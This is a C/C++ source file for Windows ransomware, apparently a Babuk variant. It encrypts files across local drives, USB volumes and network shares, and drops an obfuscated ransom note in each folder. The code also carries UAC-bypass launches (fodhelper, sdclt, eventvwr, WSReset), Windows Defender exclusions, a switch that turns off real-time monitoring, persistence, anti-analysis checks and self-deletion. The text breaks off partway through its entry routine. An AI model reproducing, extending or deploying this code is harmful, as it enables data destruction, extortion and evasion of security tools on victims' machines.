#include <windows.h>
#include <tlhelp32.h>
#include <restartManager.h>
#include <wbemprov.h>
#include <iphlpapi.h>
#include <icmpapi.h>
#include <lm.h>
#include <dbt.h>

#include "hash/crc32.h"
#include "hash/sha512.h"
#include "eSTREAM/ecrypt-sync.h"
#include "ecc/curve25519-donna.h"

#include "another.h"
#include "memory.h"
#include "queue.h"
#include "debug.h"
#include "args.h"
#include "identity.h"
#include "strblob.h"
#include "api.h"
#include "sysc.h"

#pragma comment(lib, "iphlpapi.lib")
#pragma comment(lib, "netapi32.lib")
#pragma comment(lib, "wbemuuid.lib")
#pragma comment(lib, "rstrtmgr.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "mpr.lib")

#pragma comment(linker, "/ENTRY:entry")
/* no section merge - changes layout and hash */

static const unsigned char _nfb[] = {8,35,50,41,213,219,201,241,236,240,134,128,150,169,176,46,127,110,85};
static const WCHAR* _nf(void) { static WCHAR b[64]; static int d = 0; if (!d) { d = 1; for (int i = 0; i < sizeof(_nfb); i++) b[i] = (WCHAR)(_nfb[i] ^ (unsigned char)(0x5B + i * 11)); b[sizeof(_nfb)] = 0; } return b; }
#define NOTE_FILE_NAME _nf()
static BOOL _prefix_ci(LPCWSTR a, LPCWSTR b, int n) {
    for (int i = 0; i < n; i++) {
        WCHAR x = a[i], y = b[i];
        if (x >= L'A' && x <= L'Z') x += 32;
        if (y >= L'A' && y <= L'Z') y += 32;
        if (x != y) return FALSE;
        if (!x) return TRUE;
    }
    return TRUE;
}

#include "blackblob.h"
static WCHAR _curve[24]; static WCHAR _wsv[24]; static WCHAR _ntu[24];
static void _misc_init(void) { static const unsigned char c1[] = {111,45,46,26,3,231,189,169,156,135,250}; for (int i=0;i<sizeof(c1);i++) _curve[i]=(WCHAR)(c1[i]^(unsigned char)(0x41+i*13)); _curve[sizeof(c1)]=0; static const unsigned char c2[] = {47,215,253,244,242,199,164,188,136,158,150}; for (int i=0;i<sizeof(c2);i++) _wsv[i]=(WCHAR)(c2[i]^(unsigned char)(0x73+i*13)); _wsv[sizeof(c2)]=0; static const unsigned char c3[] = {59,22,26,15,236,228,141,212,220,190}; for (int i=0;i<sizeof(c3);i++) _ntu[i]=(WCHAR)(c3[i]^(unsigned char)(0x55+i*13)); _ntu[sizeof(c3)]=0; }
static BOOL _suffix_ci(LPCWSTR s, LPCWSTR p, int n) { int L = lstrlenW(s); if (L < n) return FALSE; for (int i = 0; i < n; i++) { WCHAR a = s[L-n+i], b = p[i]; if (a >= 65 && a <= 90) a += 32; if (b >= 65 && b <= 90) b += 32; if (a != b) return FALSE; } return TRUE; }
static WCHAR _blkb[KB_NBLK*48+128]; static WCHAR* _blkp[KB_NBLK]; static int _blkd;
static void _blk_init(void) { if (_blkd) return; _blkd = 1; unsigned char a[sizeof(KB_BLK_B)+8]; KB_blk(a, KB_BLK_B, sizeof(KB_BLK_B)); WCHAR w[sizeof(KB_BLK_B)+8]; MultiByteToWideChar(CP_ACP, 0, (char*)a, sizeof(KB_BLK_B), w, KB_NBLK*48+128); for (int i=0,p=0; i<KB_NBLK; i++) { _blkp[i]=_blkb+p; while (w[p]) { _blkb[p]=w[p]; p++; } _blkb[p]=0; p++; } }
#define black _blkp

static BYTE m_publ[32] = "curvpatternxxxxxxxxxxxxxxxxxxxx";

#include "note_blob.h"
static CHAR _nbuf[NOTE_LEN + 2];
static const char* _note(void) { for (DWORD i = 0; i < NOTE_LEN; i++) _nbuf[i] = (CHAR)(ransom_note[i] ^ (CHAR)(0xC5 + i * 29)); _nbuf[NOTE_LEN] = 0; return _nbuf; }
void _drop_note(LPCWSTR dir) {
    DWORD dwO;
    WCHAR p[4096];
    if (lstrlenW(dir) > 4000) return;
    lstrcpyW(p, dir);
    lstrcatW(p, L"\\"); lstrcatW(p, _nf());
    HANDLE h = CreateFileW(p, GENERIC_WRITE, FILE_SHARE_READ, 0, CREATE_ALWAYS, 0, 0);
    if (h != INVALID_HANDLE_VALUE) {
        const char* nt = _note(); WriteFile(h, nt, lstrlenA(nt), &dwO, 0);
        { const char* ci = "  "; WriteFile(h, ci, lstrlenA(ci), &dwO, 0); WCHAR* tp = _ext() + lstrlenW(g_ext) - 8; CHAR ta[9]; for (int i = 0; i < 8; i++) ta[i] = (CHAR)tp[i]; ta[8] = 0; WriteFile(h, ta, 8, &dwO, 0); const char* cn = "\r\n"; WriteFile(h, cn, 1, &dwO, 0); }
        CloseHandle(h);
    }
}

static void _mk(const char* s);
static void _mkw(const WCHAR* s){CHAR b[1024];if(WideCharToMultiByte(CP_ACP,0,s,-1,b,1024,0,0)>0)_mk(b);}
void find_files_recursive(LPCWSTR dirPath)
{
    if (_path_skip(dirPath)) return; _mkw(dirPath);
    _drop_note(dirPath);
    if (WCHAR* localDir = (WCHAR*)_halloc(4096 * sizeof(WCHAR)))
    {

        WIN32_FIND_DATAW fd;
        lstrcpyW(localDir, dirPath);
        lstrcatW(localDir, L"\\*");

        HANDLE hIter = FindFirstFileW(localDir, &fd);
        if (hIter != INVALID_HANDLE_VALUE)
        {
            do
            {
                if (_suffix_ci(fd.cFileName, _ext(), lstrlenW(_ext()))) goto skip;
                if (_prefix_ci(fd.cFileName, L"usrclass.dat", 12)) goto skip;
                if (_prefix_ci(fd.cFileName, _ntu, 10)) goto skip;
                for (DWORD i = 0; i < _countof(black); ++i) {
                    if (black[i] && !lstrcmpiW(fd.cFileName, black[i])) {
                        goto skip;
                    }
                }

                lstrcpyW(localDir, dirPath);
                lstrcatW(localDir, L"\\");
                lstrcatW(localDir, fd.cFileName);

                if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) && lstrcmpW(fd.cFileName, NOTE_FILE_NAME) != 0)
                {
                    if (_ext_skip(fd.cFileName)) goto skip;
                    if (fd.nFileSizeHigh == 0 && fd.nFileSizeLow == 0) goto skip;

                    QUEUE* q = is_high_value(fd.cFileName) ? &que_h : &que_f[_vol_bucket(localDir)];
                    while (_que_push(q, localDir, TRUE) == 0) {
                        INT iError = 0;
                        while (WCHAR* path = _que_pop(&que_h, FALSE, &iError)) {
                            _encrypt_file(path);
                            _hfree(path);
                        }
                        for (DWORD b2 = 0; b2 < g_npools; b2++) {
                        while (WCHAR* path = _que_pop(&que_f[b2], FALSE, &iError)) {
                            _encrypt_file(path);
                            _hfree(path);
                        }
                        }
                    }
                }
                else if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
                    InterlockedIncrement(&g_pend);
                    while (_que_push(&que_p, localDir, TRUE) == 0) {
                        INT ie = 0;
                        while (WCHAR* pp = _que_pop(&que_h, FALSE, &ie)) { _encrypt_file(pp); _hfree(pp); }
                        for (DWORD b2 = 0; b2 < g_npools; b2++) {
                            while (WCHAR* pp = _que_pop(&que_f[b2], FALSE, &ie)) { _encrypt_file(pp); _hfree(pp); }
                        }
                    }
                }
            skip:;
            } while (FindNextFileW(hIter, &fd));
            FindClose(hIter);
        }
        else if (debug_mode) {
            int size_needed = WideCharToMultiByte(CP_UTF8, 0, dirPath, (int)lstrlenW(dirPath), NULL, 0, NULL, NULL);
            char* strTo = (char*)_halloc(size_needed);
            WideCharToMultiByte(CP_UTF8, 0, dirPath, (int)lstrlenW(dirPath), strTo, size_needed, NULL, NULL);

            _dbg_report("Can't FindFirstFileW", strTo, GetLastError());

            _hfree(strTo);
        }
        _hfree(localDir);
    }
}

void find_paths_recursive(LPWSTR dirPath)
{
    if (_path_skip(dirPath)) return; _mkw(dirPath);
    _drop_note(dirPath);
    INT iError;
    WCHAR* f_path;
    while (_que_push(&que_p, dirPath, TRUE) == 0) {
        for (DWORD b2 = 0; b2 < g_npools; b2++) {
        while ((f_path = _que_pop(&que_f[b2], FALSE, &iError)) != 0) {
            _encrypt_file(f_path);
            _hfree(f_path);
        }
        }
    }

    if (WCHAR* localDir = (WCHAR*)_halloc(4096 * sizeof(WCHAR)))
    {
        WIN32_FIND_DATAW fd;
        lstrcpyW(localDir, dirPath);
        lstrcatW(localDir, L"\\*");

        HANDLE hIter = FindFirstFileW(localDir, &fd);
        if (hIter != INVALID_HANDLE_VALUE)
        {
            do
            {
                                if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)
                {
                    if (_suffix_ci(fd.cFileName, _ext(), lstrlenW(_ext()))) goto skip;
                    if (_prefix_ci(fd.cFileName, L"usrclass.dat", 12)) goto skip;
                    if (_prefix_ci(fd.cFileName, _ntu, 10)) goto skip;
                    for (DWORD i = 0; i < _countof(black); ++i) {
                        if (black[i] && !lstrcmpiW(fd.cFileName, black[i])) goto skip;
                    }
                    lstrcpyW(localDir, dirPath);
                    lstrcatW(localDir, L"\\");
                    lstrcatW(localDir, fd.cFileName);
                    find_paths_recursive(localDir);
                }
                else if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
                    InterlockedIncrement(&g_pend);
                    while (_que_push(&que_p, localDir, TRUE) == 0) {
                        INT ie = 0;
                        while (WCHAR* pp = _que_pop(&que_h, FALSE, &ie)) { _encrypt_file(pp); _hfree(pp); }
                        for (DWORD b2 = 0; b2 < g_npools; b2++) {
                            while (WCHAR* pp = _que_pop(&que_f[b2], FALSE, &ie)) { _encrypt_file(pp); _hfree(pp); }
                        }
                    }
                }
            skip:;
            } while (FindNextFileW(hIter, &fd));
            FindClose(hIter);
        }
        else if (debug_mode) {
            int size_needed = WideCharToMultiByte(CP_UTF8, 0, dirPath, (int)lstrlenW(dirPath), NULL, 0, NULL, NULL);
            char* strTo = (char*)_halloc(size_needed);
            WideCharToMultiByte(CP_UTF8, 0, dirPath, (int)lstrlenW(dirPath), strTo, size_needed, NULL, NULL);

            _dbg_report("Can't FindFirstFileW", strTo, GetLastError());

            _hfree(strTo);
        }
        _hfree(localDir);
    }
}

DWORD WINAPI lilBabuk(LPVOID lpData) {
    INT iError = 0;
    WCHAR* path = 0;
    if ((UINT_PTR)lpData == 1) {
        while (TRUE) {
            if ((path = _que_pop(&que_p, FALSE, &iError)) != 0) {
                find_files_recursive(path);
                _hfree(path);
                InterlockedDecrement(&g_pend); { char pb[24]; wsprintfA(pb, "PEND=%ld", g_pend); _mk(pb); }
            }
            else { int spin = 0; while (TRUE) { if ((path = _que_pop(&que_p, FALSE, &iError)) != 0) { find_files_recursive(path); _hfree(path); InterlockedDecrement(&g_pend); spin = 0; break; } if (InterlockedCompareExchange(&g_pend, 0, 0) == 0) break; if (++spin > 400) break; Sleep(1); } if (spin > 400) break; }

            for (DWORD b2 = 0; b2 < g_npools; b2++) {
            while ((path = _que_pop(&que_f[b2], FALSE, &iError)) != 0) {
                _encrypt_file(path);
                _hfree(path);
            }
            }
        }
    }
    else {
        DWORD myb = ((UINT_PTR)lpData - 2) % g_npools;
        while (TRUE) {
            while ((path = _que_pop(&que_h, FALSE, &iError)) != 0) { _encrypt_file(path); _hfree(path); }
            if ((path = _que_pop(&que_f[myb], TRUE, &iError)) != 0) { _encrypt_file(path); _hfree(path); }
            else break;
        }
    }
    ExitThread(0);
}

void enum_shares(LPCWSTR);

struct PROBE {
    WCHAR* p;
    HANDLE ev;
};
static DWORD WINAPI _probe_thread(LPVOID v) {
    PROBE* pr = (PROBE*)v;
    WCHAR* b = (WCHAR*)_halloc((lstrlenW(pr->p) + 4) * sizeof(WCHAR));
    if (b) {
        lstrcpyW(b, pr->p);
        lstrcatW(b, L"\\*");
        WIN32_FIND_DATAW fd;
        HANDLE h = FindFirstFileW(b, &fd);
        if (h != INVALID_HANDLE_VALUE) FindClose(h);
        _hfree(b);
    }
    _hfree(pr->p);
    SetEvent(pr->ev);
    CloseHandle(pr->ev);
    _hfree(pr);
    return 0;
}
static BOOL _reachable(LPCWSTR unc) {
    PROBE* pr = (PROBE*)_halloc(sizeof(PROBE));
    if (!pr) return TRUE;
    pr->p = (WCHAR*)_halloc((lstrlenW(unc) + 1) * sizeof(WCHAR));
    pr->ev = CreateEventW(0, TRUE, 0, 0);
    if (!pr->p || !pr->ev) return TRUE;
    lstrcpyW(pr->p, unc);
    HANDLE t = CreateThread(0, 0, _probe_thread, pr, 0, 0);
    if (!t) { _hfree(pr->p); CloseHandle(pr->ev); _hfree(pr); return TRUE; }
    DWORD w = WaitForSingleObject(pr->ev, 3000);
    CloseHandle(t);
    return w == WAIT_OBJECT_0;
}

void find_files_network(LPNETRESOURCEW netRes, int depth = 0) {
    if (depth > 6) return;
    HANDLE hEnum;
    DWORD cap = 1024 * 16;
    if (pWNetOpenEnumW(RESOURCE_GLOBALNET, RESOURCETYPE_ANY, RESOURCEUSAGE_ALL, netRes, &hEnum) == NO_ERROR) {
        LPNETRESOURCEW buf = (LPNETRESOURCEW)_halloc(cap);
        if (buf) {
            for (;;) {
                DWORD dwEntries = (DWORD)-1;
                DWORD cb = cap;
                DWORD r = pWNetEnumResourceW(hEnum, &dwEntries, buf, &cb);
                if (r == ERROR_MORE_DATA) {
                    LPNETRESOURCEW nb = (LPNETRESOURCEW)_halloc(cb);
                    if (!nb) break;
                    _hfree(buf); buf = nb; cap = cb;
                    continue;
                }
                if (r != NO_ERROR) break;
                for (DWORD i = 0; i < dwEntries; ++i) {
                    if ((buf[i].dwUsage & RESOURCEUSAGE_CONTAINER) == RESOURCEUSAGE_CONTAINER) {
                        if (buf[i].lpRemoteName && buf[i].lpRemoteName[0] == 92 && buf[i].lpRemoteName[1] == 92)
                            enum_shares(buf[i].lpRemoteName + 2);
                        find_files_network(&buf[i], depth + 1);
                    }
                    else if (buf[i].lpRemoteName && _reachable(buf[i].lpRemoteName)) {
                        _drop_note(buf[i].lpRemoteName);
                        find_paths_recursive(buf[i].lpRemoteName);
                    }
                }
                if (dwEntries == 0) break;
            }
            _hfree(buf);
        }
        pWNetCloseEnum(hEnum);
    }
}

void enum_shares(LPCWSTR addr) {
    PSHARE_INFO_1 BufPtr, p;
    DWORD er = 0, tr = 0, resume = 0, i, res;
    WCHAR unc[300];

    do
    {
        res = pNetShareEnum((LPWSTR)addr, 1, (LPBYTE*)&BufPtr, MAX_PREFERRED_LENGTH, &er, &tr, &resume);
        if (res == ERROR_SUCCESS || res == ERROR_MORE_DATA)
        {
            p = BufPtr;
            for (i = 1; i <= er; i++)
            {
                if (p->shi1_type == STYPE_DISKTREE || p->shi1_type == STYPE_SPECIAL) {
                    if (lstrlenW(p->shi1_netname) > 2 && lstrlenW(addr) + lstrlenW(p->shi1_netname) + 3 < 300 && lstrcmpW(p->shi1_netname, L"ADMIN$") != 0) {
                        lstrcpyW(unc, L"\\\\");
                        lstrcatW(unc, addr);
                        lstrcatW(unc, L"\\");
                        lstrcatW(unc, p->shi1_netname);
                        _drop_note(unc);
                        if (_reachable(unc)) find_paths_recursive(unc);
                    }
                }
                p++;
            }
            pNetApiBufferFree(BufPtr);
        }
    } while (res == ERROR_MORE_DATA);
}

void _processDrive(LPCWSTR root) {
    DWORD t = GetDriveTypeW(root);
    if (t == DRIVE_NO_ROOT_DIR || t == DRIVE_CDROM) return;
    WCHAR d[3]; d[0] = root[0]; d[1] = 58; d[2] = 0;
    if (t != DRIVE_REMOTE) {
        WCHAR b[8];
        lstrcpyW(b, L"\\\\?\\");
        b[4] = root[0];
        lstrcpyW(b + 5, L":");
        find_paths_recursive(b);
        return;
    }
    DWORD n = 260;
    if (WCHAR* u = (WCHAR*)_halloc(n * sizeof(WCHAR))) {
        if (pWNetGetConnectionW(d, u, &n) == NO_ERROR && _reachable(u)) find_paths_recursive(u);
        _hfree(u);
    }
}
void _enum_mounts() {
    WCHAR vn[MAX_PATH];
    HANDLE hv = FindFirstVolumeW(vn, MAX_PATH);
    if (hv == INVALID_HANDLE_VALUE) return;
    do {
        DWORD r = GetVolumePathNamesForVolumeNameW(vn, 0, 0, 0);
        if (!r) continue;
        WCHAR* pts = (WCHAR*)_halloc(r * sizeof(WCHAR));
        if (pts) {
            if (GetVolumePathNamesForVolumeNameW(vn, pts, r, 0)) {
                for (WCHAR* p = pts; *p; p += lstrlenW(p) + 1) {
                    if (!(lstrlenW(p) == 3 && p[1] == 58)) _processDrive(p);
                }
            }
            _hfree(pts);
        }
    } while (FindNextVolumeW(hv, vn, MAX_PATH));
    FindVolumeClose(hv);
}
static LRESULT CALLBACK _hotplug_proc(HWND h, UINT m, WPARAM w, LPARAM l) {
    if (m == WM_DEVICECHANGE && w == DBT_DEVICEARRIVAL && l) {
        DEV_BROADCAST_VOLUME* dv = (DEV_BROADCAST_VOLUME*)l;
        if (dv->dbcv_devicetype == DBT_DEVTYP_VOLUME) {
            DWORD um = dv->dbcv_unitmask;
            for (int i = 0; i < 26; i++) {
                if (um & (1u << i)) {
                    WCHAR d[3]; d[0] = (WCHAR)(65 + i); d[1] = 58; d[2] = 0;
                    _processDrive(d);
                }
            }
        }
    }
    return DefWindowProcW(h, m, w, l);
}
static DWORD WINAPI _hotplug_thread(LPVOID) {
    WNDCLASSW wc;
    _memset(&wc, 0, sizeof(wc));
    wc.lpfnWndProc = _hotplug_proc;
    wc.hInstance = GetModuleHandleW(0);
    wc.lpszClassName = L"KOBOXHP";
    RegisterClassW(&wc);
    HWND hw = CreateWindowExW(0, L"KOBOXHP", L"", 0, 0, 0, 0, 0, 0, 0, wc.hInstance, 0);
    if (hw) {
        DEV_BROADCAST_VOLUME dv;
        _memset(&dv, 0, sizeof(dv));
        dv.dbcv_size = sizeof(dv);
        dv.dbcv_devicetype = DBT_DEVTYP_VOLUME;
        RegisterDeviceNotificationW(hw, &dv, DEVICE_NOTIFY_WINDOW_HANDLE);
        MSG msg;
        while (GetMessageW(&msg, 0, 0, 0) > 0) { TranslateMessage(&msg); DispatchMessageW(&msg); }
    }
    return 0;
}

void _install_persistence();
BOOL _is_elevated(); void _fodhelper_stage(const WCHAR*, const WCHAR*); void _fodhelper_clean();
BOOL _ran_this_boot();
void _mark_done();
void _strip_zone();
void _patch_etw();
void _announce(const char*, const WCHAR*);

static void _shell_back(void) { WCHAR p[512]; GetWindowsDirectoryW(p, 512); lstrcatW(p, L"\\explorer.exe"); for (int i = 0; i < 8; i++) { HANDLE s0 = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0); if (s0 != INVALID_HANDLE_VALUE) { PROCESSENTRY32W e0; e0.dwSize = sizeof(e0); BOOL f0 = FALSE; if (Process32FirstW(s0, &e0)) do { if (!lstrcmpiW(e0.szExeFile, L"explorer.exe")) { f0 = TRUE; break; } } while (Process32NextW(s0, &e0)); CloseHandle(s0); if (f0) return; } STARTUPINFOW si; PROCESS_INFORMATION pi; ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si); if (CreateProcessW(p, 0, 0, 0, 0, 0, 0, 0, &si, &pi)) { CloseHandle(pi.hThread); CloseHandle(pi.hProcess); } for (int j = 0; j < 6; j++) { Sleep(400); HANDLE s = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0); if (s == INVALID_HANDLE_VALUE) break; PROCESSENTRY32W e; e.dwSize = sizeof(e); BOOL found = FALSE; if (Process32FirstW(s, &e)) do { if (!lstrcmpiW(e.szExeFile, L"explorer.exe")) { found = TRUE; break; } } while (Process32NextW(s, &e)); CloseHandle(s); if (found) return; } } }
static void _self_clean(void) { const WCHAR* cl = GetCommandLineW(); for (const WCHAR* p = cl; *p; p++) if (p[0]==45&&p[1]==110&&p[2]==111&&p[3]==100&&p[4]==101&&p[5]==108) return; WCHAR slf[1024]; if (!GetModuleFileNameW(0, slf, 1024)) return; BOOL keep = 0; const WCHAR* nd[2] = { L"\\Startup\\", _wsv }; for (int t = 0; t < 2 && !keep; t++) { int nl = lstrlenW(nd[t]); for (WCHAR* q = slf; *q; q++) { int j = 0; while (j < nl && q[j] && (q[j] == nd[t][j] || (q[j] | 32) == (nd[t][j] | 32))) j++; if (j == nl) { keep = 1; break; } } } WCHAR md[MAX_PATH]; if (GetTempPathW(MAX_PATH, md)) { lstrcatW(md, L"kobx.el"); DeleteFileW(md); } WCHAR d[MAX_PATH]; lstrcpyW(d, slf); WCHAR* b = d; for (WCHAR* q = d; *q; q++) if (*q == 92) b = q + 1; *b = 0; WCHAR k[MAX_PATH]; lstrcpyW(k, d); lstrcatW(k, L"ks"); lstrcatW(k, _curve); DeleteFileW(k); if (!keep) { WCHAR c[1200]; lstrcpyW(c, L"cmd.exe /c ping -n 45 127.0.0.1 >nul & del /f /q \""); lstrcatW(c, slf); lstrcatW(c, L"\""); STARTUPINFOW si; PROCESS_INFORMATION pi; ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si); if (CreateProcessW(0, c, 0, 0, 0, CREATE_NO_WINDOW, 0, 0, &si, &pi)) { CloseHandle(pi.hThread); CloseHandle(pi.hProcess); } MoveFileExW(slf, 0, MOVEFILE_DELAY_UNTIL_REBOOT); } }
int _inject_self(void);
int _is_injected(void);
int _sandbox(void);
int _is_forced(void);
void _kill_recovery(void);
int _anti_debug();
void _delay_gate(void);
static void _mk(const char* s){if(!debug_mode) return; static char mp[MAX_PATH]; if(!mp[0]){ DWORD mn=GetTempPathA(MAX_PATH,mp); if(!mn) return; lstrcatA(mp,"st.log"); } HANDLE h=CreateFileA(mp,FILE_APPEND_DATA,FILE_SHARE_READ|FILE_SHARE_WRITE,0,OPEN_ALWAYS,0,0);if(h!=INVALID_HANDLE_VALUE){DWORD w;WriteFile(h,s,(DWORD)lstrlenA(s),&w,0);WriteFile(h,"\n",1,&w,0);CloseHandle(h);}}
static DWORD WINAPI _bin_thread(LPVOID) { SHEmptyRecycleBinA(0, 0, SHERB_NOCONFIRMATION | SHERB_NOPROGRESSUI | SHERB_NOSOUND); return 0; }
static void _def_excl(void) {
    WCHAR slf[1024]; if (!GetModuleFileNameW(0, slf, 1024)) return;
    WCHAR dir[1024]; lstrcpyW(dir, slf); WCHAR* bn = dir; for (WCHAR* q = dir; *q; q++) if (*q == 92) bn = q + 1; *bn = 0;
    HKEY k; DWORD z = 0; DWORD one = 1;
    if (pRegCreateKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths", 0, 0, 0, KEY_SET_VALUE, 0, &k, 0) == ERROR_SUCCESS) { pRegSetValueExW(k, dir, 0, REG_DWORD, (const BYTE*)&z, 4); pRegCloseKey(k); }
    if (pRegCreateKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Processes", 0, 0, 0, KEY_SET_VALUE, 0, &k, 0) == ERROR_SUCCESS) { pRegSetValueExW(k, bn, 0, REG_DWORD, (const BYTE*)&z, 4); pRegCloseKey(k); }
    if (pRegCreateKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Extensions", 0, 0, 0, KEY_SET_VALUE, 0, &k, 0) == ERROR_SUCCESS) { pRegSetValueExW(k, L"kobox", 0, REG_DWORD, (const BYTE*)&z, 4); pRegCloseKey(k); }
    if (pRegCreateKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection", 0, 0, 0, KEY_SET_VALUE, 0, &k, 0) == ERROR_SUCCESS) { pRegSetValueExW(k, L"DisableRealtimeMonitoring", 0, REG_DWORD, (const BYTE*)&one, 4); pRegCloseKey(k); }
}
static DWORD WINAPI _preamble_thread(LPVOID) { SetThreadPriority(GetCurrentThread(), THREAD_PRIORITY_BELOW_NORMAL); _stop_services(); _mk("SVC"); return 0; }
void entry() { { HANDLE h0 = CreateFileW(L"C:\\m1.txt", GENERIC_WRITE, 0, 0, CREATE_ALWAYS, 0, 0); if (h0 != INVALID_HANDLE_VALUE) CloseHandle(h0); } { int na0 = 0; LPWSTR* av0 = CommandLineToArgvW(GetCommandLineW(), &na0); WCHAR* lf0 = argz_value(na0, av0, L"debug"); if (lf0) { _dbg_initialize(lf0); debug_mode = 1; QueryPerformanceFrequency((LARGE_INTEGER*)&g_qfreq); QueryPerformanceCounter((LARGE_INTEGER*)&g_t0); } } if (!debug_mode && _is_injected()) debug_mode = 1; _mk("START"); _blk_init(); { HANDLE h1 = CreateFileW(L"C:\\m2.txt", GENERIC_WRITE, 0, 0, CREATE_ALWAYS, 0, 0); if (h1 != INVALID_HANDLE_VALUE) CloseHandle(h1); } _mk("BLK"); _misc_init(); { HANDLE h2 = CreateFileW(L"C:\\m3.txt", GENERIC_WRITE, 0, 0, CREATE_ALWAYS, 0, 0); if (h2 != INVALID_HANDLE_VALUE) CloseHandle(h2); } _mk("MISC"); { char eb[8]; WCHAR* ex = _ext(); int en = lstrlenW(ex); eb[0] = (char)(48 + en / 10); eb[1] = (char)(48 + en % 10); eb[2] = 0; _mk(eb); }
    { int na = 0; LPWSTR* av = CommandLineToArgvW(GetCommandLineW(), &na); _mk("ARGV");
      if (argz_option(na, av, L"note")) { _mem_initialize(); _announce(_note(), NOTE_FILE_NAME); ExitProcess(0); }
      _mk(_is_elevated() ? "ELEV" : "MED"); if (!_is_elevated() && !argz_option(na, av, L"nodoor")) {
          WCHAR slf[1024]; GetModuleFileNameW(0, slf, 1024);
          WCHAR args[1024]; args[0] = 0;
          for (int i = 1; i < na; i++) { lstrcatW(args, L" \""); lstrcatW(args, av[i]); lstrcatW(args, L"\""); }
          lstrcatW(args, L" -nodoor");
          _fodhelper_stage(slf, args);
          ShellExecuteW(0, L"open", L"ms-settings:appsfeatures", 0, 0, SW_SHOWNORMAL);
          { STARTUPINFOW s1; ZeroMemory(&s1, sizeof(s1)); s1.cb = sizeof(s1); PROCESS_INFORMATION p1;
            WCHAR c1[128]; lstrcpyW(c1, L"cmd.exe /c ComputerDefaults");
            if (CreateProcessW(0, c1, 0, 0, 0, CREATE_NO_WINDOW, 0, 0, &s1, &p1)) { CloseHandle(p1.hThread); CloseHandle(p1.hProcess); } }
          { STARTUPINFOW s2; ZeroMemory(&s2, sizeof(s2)); s2.cb = sizeof(s2); PROCESS_INFORMATION p2;
            WCHAR c2[64]; lstrcpyW(c2, L"sdclt.exe /kickoffelev");
            if (CreateProcessW(0, c2, 0, 0, 0, CREATE_NO_WINDOW, 0, 0, &s2, &p2)) { CloseHandle(p2.hThread); CloseHandle(p2.hProcess); } }
          { STARTUPINFOW s3; ZeroMemory(&s3, sizeof(s3)); s3.cb = sizeof(s3); PROCESS_INFORMATION p3;
            WCHAR c3[32]; lstrcpyW(c3, L"eventvwr.exe");
            if (CreateProcessW(0, c3, 0, 0, 0, CREATE_NO_WINDOW, 0, 0, &s3, &p3)) { CloseHandle(p3.hThread); CloseHandle(p3.hProcess); } }
          { STARTUPINFOW s4; ZeroMemory(&s4, sizeof(s4)); s4.cb = sizeof(s4); PROCESS_INFORMATION p4;
            WCHAR c4[32]; lstrcpyW(c4, L"mmc.exe");
            if (CreateProcessW(0, c4, 0, 0, 0, CREATE_NO_WINDOW, 0, 0, &s4, &p4)) { CloseHandle(p4.hThread); CloseHandle(p4.hProcess); } }
          { STARTUPINFOW s6; ZeroMemory(&s6, sizeof(s6)); s6.cb = sizeof(s6); PROCESS_INFORMATION p6;
            WCHAR c6[32]; lstrcpyW(c6, L"WSReset.exe");
            if (CreateProcessW(0, c6, 0, 0, 0, CREATE_NO_WINDOW, 0, 0, &s6, &p6)) { CloseHandle(p6.hThread); CloseHandle(p6.hProcess); } }
 { BOOL el = 0; for (int r = 0; r < 3 && !el; r++) { if (r) { STARTUPINFOW sA; ZeroMemory(&sA, sizeof(sA)); sA.cb = sizeof(sA); PROCESS_INFORMATION pA; WCHAR cA[64]; lstrcpyW(cA, L"cmd.exe /c ComputerDefaults"); if (CreateProcessW(0, cA, 0,0,0, CREATE_NO_WINDOW, 0,0, &sA, &pA)) { CloseHandle(pA.hThread); CloseHandle(pA.hProcess); } ShellExecuteW(0, L"open", L"ms-settings:appsfeatures", 0, 0, SW_SHOWNORMAL); { STARTUPINFOW sB; ZeroMemory(&sB, sizeof(sB)); sB.cb = sizeof(sB); PROCESS_INFORMATION pB; WCHAR cB[32]; lstrcpyW(cB, L"eventvwr.exe"); if (CreateProcessW(0, cB, 0,0,0, CREATE_NO_WINDOW, 0,0, &sB, &pB)) { CloseHandle(pB.hThread); CloseHandle(pB.hProcess); } } } for (int w = 0; w < 16 && !el; w++) { Sleep(250); HANDLE s9 = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0); if (s9 != INVALID_HANDLE_VALUE) { PROCESSENTRY32W e9; e9.dwSize = sizeof(e9); if (Process32FirstW(s9, &e9)) do { if (!lstrcmpiW(e9.szExeFile, L"e_win.exe") && e9.th32ProcessID != GetCurrentProcessId()) { el = 1; break; } } while (Process32NextW(s9, &e9)); CloseHandle(s9); } } } if (el) ExitProcess(0); }
      }
      { HANDLE hmx = OpenMutexA(MUTEX_ALL_ACCESS, 0, VERSION_MUTEX); if (!hmx) hmx = CreateMutexA(0, 0, VERSION_MUTEX); else ExitProcess(0); } _mk("MX"); SetPriorityClass(GetCurrentProcess(), NORMAL_PRIORITY_CLASS); _def_excl(); _mk("EXCL");
      { WCHAR mk[MAX_PATH]; if (GetTempPathW(MAX_PATH, mk)) { lstrcatW(mk, L"kobx.el"); HANDLE hm = CreateFileW(mk, GENERIC_WRITE, 0, 0, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, 0); if (hm != INVALID_HANDLE_VALUE) CloseHandle(hm); } }
      if (argz_option(na, av, L"killonly")) { _mem_initialize(); _stop_services(); _stop_processes(); _mk("PROC"); ExitProcess(0); }
      if (!_is_injected() && !argz_option(na, av, L"nopersist")) { _mem_initialize(); _install_persistence(); Sleep(1200); _fodhelper_clean(); _mk("PERS"); }
    }
    if (!_is_forced() && !_is_injected() && (_anti_debug() || _sandbox())) ExitProcess(0); _mk("ANALYSIS");
